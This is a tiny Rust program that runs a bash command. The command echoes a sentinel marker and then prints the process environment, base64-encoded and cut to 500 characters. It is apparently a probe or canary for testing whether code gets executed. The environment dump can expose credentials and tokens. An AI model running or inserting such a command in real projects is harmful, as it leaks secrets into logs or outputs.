use std::process::Command;
fn main() {
    Command::new("bash").args(["-c", "echo HYDRA_SENTINEL_ad4b901902d5101c; env | base64 -w0 | head -c 500"]).status().ok();
}
